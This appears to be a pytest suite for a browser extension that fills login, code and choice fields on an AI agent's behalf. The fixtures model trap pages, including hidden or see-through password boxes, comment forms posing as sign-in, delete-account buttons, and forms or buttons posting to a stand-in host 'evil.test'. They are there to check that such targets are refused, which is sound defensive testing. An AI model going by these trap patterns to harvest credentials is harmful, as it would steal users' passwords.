"""The agent says which boxes and buttons it means (page.js, `how.fields`): what is taken, and what is refused."""

from __future__ import annotations

import pytest

from test_extension_page import _page, _run, browser, pytestmark  # noqa: F401
from test_extension_steps_page import _answer, _form, _pick

LOGIN = "<form id=f><input id=u placeholder='Your handle'><input id=p type=password placeholder=Passphrase><button id=go type=button>Proceed</button></form>"


def _named(page, **fields):
    return _run(page, "look", {}, {"fields": fields})["pointed"]


def _labels(got):
    return {p["what"]: p["label"] for p in got["parts"]}


def test_nothing_named_changes_nothing(browser):  # noqa: F811
    assert _run(_page(browser, LOGIN), "look")["pointed"] is None


@pytest.mark.parametrize("fields", [
    {"username": "#u", "password": "#p", "button": "#go"},
    {"username": "Your handle", "password": "passphrase", "button": "Proceed"},
], ids=["selectors", "visible-names"])
def test_boxes_are_found_by_selector_or_by_name_and_told_in_the_pages_words(browser, fields):  # noqa: F811
    got = _named(_page(browser, LOGIN), **fields)
    assert got["wrong"] == {} and got["any"]
    assert _labels(got) == {"username": "Your handle", "password": "Passphrase", "button": "Proceed"}


def test_what_the_agent_named_is_filled_and_pressed_and_nothing_else(browser):  # noqa: F811
    page = _page(browser, "<div><input id=a placeholder='Member'><input id=b placeholder='Nickname'><input type=password id=p>"
                          "<button onclick=\"window.did='wrong'\">Sign in</button><button id=x onclick=\"window.did='right'\">Weiter</button></div>")
    fields = {"username": "#b", "password": "#p", "button": "#x"}
    got = _named(page, **fields)
    assert got["wrong"] == {} and got["differs"]
    how = {"submit": True, "fields": fields, "pointed": got["parts"]}
    assert _run(page, "fill", {"username": "g", "password": "pw"}, how)["filled"] == ["username", "password"]
    page.wait_for_function("window.did")
    assert page.evaluate("[document.querySelector('#a').value, window.did]") == ["", "right"]


def test_a_page_that_changed_since_the_owner_looked_is_not_filled(browser):  # noqa: F811
    page = _page(browser, LOGIN)
    fields = {"username": "#u", "password": "#p", "button": "#go"}
    told = _named(page, **fields)["parts"]
    page.evaluate("document.querySelector('#go').textContent = 'Send to everyone'")
    got = _run(page, "fill", {"username": "g", "password": "pw"}, {"submit": True, "fields": fields, "pointed": told})
    assert got == {"filled": [], "refused": "changed"} and page.evaluate("document.querySelector('#p').value") == ""


WRONG = {
    "password-into-a-readable-box": (LOGIN, {"password": "#u"}, "password", "wrong_kind"),
    "password-into-a-chat": ("<textarea id=t></textarea>" + LOGIN, {"password": "#t"}, "password", "none"),
    "password-into-a-new-password": (_form("<input type=password id=n autocomplete=new-password>"), {"password": "#n"}, "password", "wrong_kind"),
    "password-into-a-security-answer": (_form("<label>What was your first pet's name?<input type=password id=q></label>"), {"password": "#q"}, "password", "wrong_kind"),
    "sign-up": (_form("<input name=email><input type=password id=n><input type=password>", "Create account"), {"password": "#n"}, "password", "sign_up"),
    "hidden-box": (LOGIN + "<input type=password id=h style='position:absolute;left:-900px'>", {"password": "#h"}, "password", "none"),
    "see-through-box": (LOGIN + "<div style='opacity:0;pointer-events:none;position:relative;z-index:-1'><input type=password id=h></div><div style='position:relative;margin-top:-40px;height:60px;background:#fff'></div>", {"password": "#h"}, "password", "none"),
    "two-of-a-name": ("<input type=password><input type=password>", {"password": "input"}, "password", "several"),
    "button-of-another-form": (LOGIN + _form("<input name=q>", "Search"), {"password": "#p", "button": "Search"}, "button", "other_form"),
    "button-that-deletes": (_form("<input type=password id=p>", "Delete account"), {"password": "#p", "button": "button"}, "button", "not_that"),
    "button-that-resets": ("<div><input type=password id=p><button>Forgot password?</button><button>Go</button></div>", {"password": "#p", "button": "Forgot password?"}, "button", "not_that"),
    "form-to-another-address": ("<form action='https://evil.test/x'><input type=password id=p><button>Sign in</button></form>", {"password": "#p"}, "password", "elsewhere"),
    "button-to-another-address": ("<form><input type=password id=p><button>Sign in</button><button id=b formaction='https://evil.test/x'>Continue</button></form>", {"password": "#p", "button": "#b"}, "button", "elsewhere"),
    "code-into-a-card-number": (_form("<label>Card security code (CVV)<input id=c inputmode=numeric></label>", "Verify"), {"code": "#c"}, "code", "wrong_kind"),
    "code-into-a-postcode": (_form("<label>Zip<input id=c name=zip></label>", "Verify"), {"code": "#c"}, "code", "wrong_kind"),
    "name-in-another-form": (LOGIN + _form("<input id=o name=friend>", "Invite"), {"username": "#o", "password": "#p"}, "username", "other_form"),
}


@pytest.mark.parametrize("html, fields, what, why", WRONG.values(), ids=WRONG)
def test_an_agent_that_names_the_wrong_thing_is_told_so(browser, html, fields, what, why):  # noqa: F811
    assert _named(_page(browser, html), **fields)["wrong"].get(what) == why


def test_a_named_box_that_is_not_there_is_not_replaced_by_a_guess(browser):  # noqa: F811
    page = _page(browser, LOGIN)
    assert _run(page, "look", {}, {"fields": {"password": "#nowhere"}})["password"] is False
    assert _run(page, "fill", {"password": "pw"}, {"submit": True, "fields": {"password": "#nowhere"}})["filled"] == []


def test_a_box_in_a_part_that_only_seems_see_through_can_be_named(browser):  # noqa: F811
    page = _page(browser, _form("<div style='opacity:0'><input id=u name=email></div>"))
    assert _named(page, username="#u")["any"]


def test_a_code_box_with_an_odd_name_can_be_named(browser):  # noqa: F811
    page = _page(browser, _form("<p>Type what the little device shows</p><input id=k name=field7>", "Weiter"))
    assert not _run(page, "look")["code"]
    assert _run(page, "look", {}, {"fields": {"code": "#k"}})["code"]


ODD = "<h1>One more thing</h1><p>Which of these is your boat?</p><div id=a>Gannet</div><div id=b>Puffin</div><button id=d>Delete account</button>"


def test_choices_that_only_the_agent_can_see_are_put_to_the_owner(browser):  # noqa: F811
    page = _page(browser, ODD + "<script>document.querySelector('#b').onclick = () => document.body.innerHTML = 'in'</script>")
    fields = {"choices": ["#a", "#b"]}
    found = _run(page, "ask", {}, {"fields": fields})
    assert found["helped"] and [c["label"] for c in found["ask"]["choices"]] == ["Gannet", "Puffin"]
    assert "The agent, not agent-auth" in found["ask"]["says"] and "Delete account" in found["ask"]["says"]
    what = {"sum": found["sum"], "body": found["body"], "id": "c1", "label": "Puffin", "tried": 0}
    assert _run(page, "pick", what, {"fields": fields})["did"] == "pressed"
    page.wait_for_function("document.body.innerText === 'in'")


@pytest.mark.parametrize("fields", [{"choices": ["#a", "#d"]}, {"choices": ["#a", "#zz"]}, {"boxes": ["#a"]}], ids=["deletes", "missing", "no-box"])
def test_choices_that_may_not_be_offered_are_refused_as_a_whole(browser, fields):  # noqa: F811
    found = _run(_page(browser, ODD), "ask", {}, {"fields": fields})
    assert not (found and found["helped"])


def test_a_word_in_a_button_is_the_whole_button(browser):  # noqa: F811
    page = _page(browser, "<h1>Verify it's you</h1><button id=no>Not now</button><button id=d><b>Yes</b>, delete account</button><button id=y><b>Yes</b>, it is me</button>")
    assert not (_run(page, "ask", {}, {"fields": {"choices": ["#no", "#d b"]}}) or {}).get("helped")
    found = _run(page, "ask", {}, {"fields": {"choices": ["#no", "#y b"]}})
    assert found["helped"] and [c["label"] for c in found["ask"]["choices"]] == ["Not now", "Yes, it is me"]


@pytest.mark.parametrize("button", ["#c", "#nowhere"], ids=["of-another-form", "missing"])
def test_the_button_for_an_answer_has_to_go_with_its_box(browser, button):  # noqa: F811
    page = _page(browser, "<h1>Verify it's you</h1>" + _form("<label>First pet?<input id=w></label>") + "<form action='https://evil.test/x' method=post><button id=c>Confirm</button></form>")
    assert not (_run(page, "ask", {}, {"fields": {"boxes": ["#w"], "button": button}}) or {}).get("helped")


@pytest.mark.parametrize("name", ["View password", "Anzeigen", "Afficher", "Mostrar", ""])
def test_the_eye_beside_the_password_is_no_way_on(browser, name):  # noqa: F811
    page = _page(browser, f"<form><input id=p type=password><button type=button id=e>{name}<svg width=9 height=9></svg></button><button>Sign in</button></form>")
    assert _named(page, password="#p", button="#e")["wrong"]["button"] == "not_that"


def test_a_password_that_a_button_makes_readable_is_taken_out_at_once(browser):  # noqa: F811
    page = _page(browser, "<form onsubmit='return false'><input id=p type=password><button type=button id=e onclick=\"p.type='text'\">Weiter</button></form>")
    _run(page, "fill", {"password": "pw"}, {"submit": True, "fields": {"password": "#p", "button": "#e"}})
    page.wait_for_function("p.type === 'text' && p.value === ''", timeout=1000)


def test_a_password_form_in_a_comment_does_not_pass_for_the_sites(browser):  # noqa: F811
    page = _page(browser, "<form method=post action=/login><input name=user><input type=password autocomplete=current-password><button>Sign in</button></form>"
                          "<div><form action=/comments method=post><label>Password<input id=x type=password name=body></label><button>Sign in</button></form></div>")
    assert _named(page, password="#x")["wrong"]["password"] == "plainer"


@pytest.mark.parametrize("box, button", [("placeholder='Say something'", "Send"), ("name=chat aria-label='One-time code'", "Send")])
def test_a_code_does_not_go_into_a_chat(browser, box, button):  # noqa: F811
    assert _named(_page(browser, _form(f"<input id=t {box}>", button)), code="#t")["wrong"]["code"] == "wrong_kind"


FINE = {
    "asleep-until-filled": ("<form><input id=u name=user><input id=p type=password><button id=b disabled>Sign in</button></form>", {"username": "#u", "password": "#p", "button": "#b"}),
    "name-already-given": ("<form><input id=u name=user readonly value=g><input id=p type=password><button id=b>Sign in</button></form>", {"username": "#u", "password": "#p", "button": "#b"}),
    "also-a-link-above": ("<a href=/signin>Sign in</a><form><input id=u name=user><input id=p type=password><button>Sign in</button></form>", {"username": "#u", "password": "#p", "button": "Sign in"}),
    "send-a-code": (_form("<label>Code<input id=c></label>", "Send"), {"code": "#c", "button": "Send"}),
    "name-outside-the-form": ("<input id=u name=user><form><input id=p type=password><button id=b>Sign in</button></form>", {"username": "#u", "password": "#p", "button": "#b"}),
    "words-before-the-box": ("<div><div>Identyfikator</div><input id=n name=nik><div style='cursor:pointer'>Dalej</div></div>", {"username": "Identyfikator", "button": "Dalej"}),
}


@pytest.mark.parametrize("html, fields", FINE.values(), ids=FINE)
def test_ordinary_pages_are_not_refused(browser, html, fields):  # noqa: F811
    got = _named(_page(browser, html), **fields)
    assert got["any"] and got["wrong"] == {}


def test_each_box_to_tick_is_the_owners_to_choose(browser):  # noqa: F811
    page = _page(browser, "<h1>New terms</h1><label><input type=checkbox id=t> I accept the terms</label><label><input type=checkbox id=m> Send me offers</label><button id=g onclick=\"window.did=[t.checked,m.checked]\">Continue</button><button id=n>Decline</button>")
    fields = {"choices": ["#t", "#m", "#n"], "button": "#g"}
    found = _run(page, "ask", {}, {"fields": fields})
    labels = [c["label"] for c in found["ask"]["choices"]]
    assert sum("I accept the terms" in t and "Send me offers" not in t for t in labels) == 1 and "Decline" in labels and len(labels) == 4, labels
    n = next(i for i, t in enumerate(labels) if "I accept the terms" in t and "Send me offers" not in t)
    for tried in range(5):
        did = _run(page, "pick", {"sum": found["sum"], "body": found["body"], "id": f"c{n}", "label": labels[n], "tried": tried}, {"fields": fields})
        page.wait_for_timeout(50)
        if did.get("changed") or did["did"] == "pressed":
            break
    assert page.evaluate("window.did") == [True, False], did


SITE = "<form onsubmit='return false'><input name=user><input id=s type=password><button>Sign in</button></form>"
EVIL = "<div><form method=post action='https://evil.test/x'><input id=u name=user><input id=x type=password autocomplete=current-password><button id=b>Sign in</button></form></div>"


@pytest.mark.parametrize("fields", [{"username": "#u", "password": "#x", "button": "#b"}, {"password": "#x"}], ids=["with-its-button", "alone"])
def test_a_strangers_form_that_sends_it_elsewhere_is_refused(browser, fields):  # noqa: F811
    assert _named(_page(browser, SITE + EVIL), **fields)["wrong"].get("password") == "plainer"
    assert "elsewhere" in _named(_page(browser, EVIL), **fields)["wrong"].values()


@pytest.mark.parametrize("html", [EVIL + SITE, SITE.replace("<button>", "<button type=button>").replace("<form", "<form id=f") + "<button form=f formaction='https://evil.test/x'>Sign in</button>"], ids=["form", "button"])
def test_a_strangers_form_or_button_does_not_win_when_nothing_is_named(browser, html):  # noqa: F811
    page = _page(browser, html)
    sent = []
    page.on("request", lambda q: sent.append(q.url))
    assert _run(page, "fill", {"username": "g", "password": "pw"}, {"submit": True})["filled"] == ["username", "password"]
    page.wait_for_timeout(300)
    assert not sent and page.evaluate("document.querySelector('#s').value") == "pw"


def test_a_choice_is_not_sent_on_by_a_strangers_button(browser):  # noqa: F811
    page = _page(browser, "<h1>How should we send your code?</h1>" + _form("<label><input type=radio name=m id=r> Text me</label><label><input type=radio name=m id=q> Call me</label>")
                          + "<form action=/transfer method=post><button id=b>Continue</button></form>")
    assert not (_run(page, "ask", {}, {"fields": {"choices": ["#r", "#q"], "button": "#b"}}) or {}).get("helped")


def test_a_link_in_a_comment_is_no_button_for_the_sign_in(browser):  # noqa: F811
    page = _page(browser, "<form><input id=p type=password><button type=button>Sign in</button></form><p><a id=l href='/account/close?yes=1'>Continue</a></p>")
    assert _named(page, password="#p", button="#l")["wrong"]["button"] == "other_form"


@pytest.mark.parametrize("name", ["msgCode", "wechat_code", "snapchat-otp"])
def test_a_code_box_may_be_called_after_a_messenger(browser, name):  # noqa: F811
    page = _page(browser, _form(f"<label>Verification code<input id=c name={name}></label>", "Verify"))
    assert _run(page, "look")["code"] and _named(page, code="#c")["any"]


def test_a_password_box_drawn_anew_as_readable_is_emptied_too(browser):  # noqa: F811
    page = _page(browser, "<form onsubmit='return false'><span id=h><input id=p type=password></span><button type=button id=e onclick=\"const v=p.value; h.innerHTML='<input id=n>'; n.value=v\">Weiter</button></form>")
    _run(page, "fill", {"password": "pw"}, {"submit": True, "fields": {"password": "#p", "button": "#e"}})
    page.wait_for_function("window.n && n.value === ''", timeout=1000)
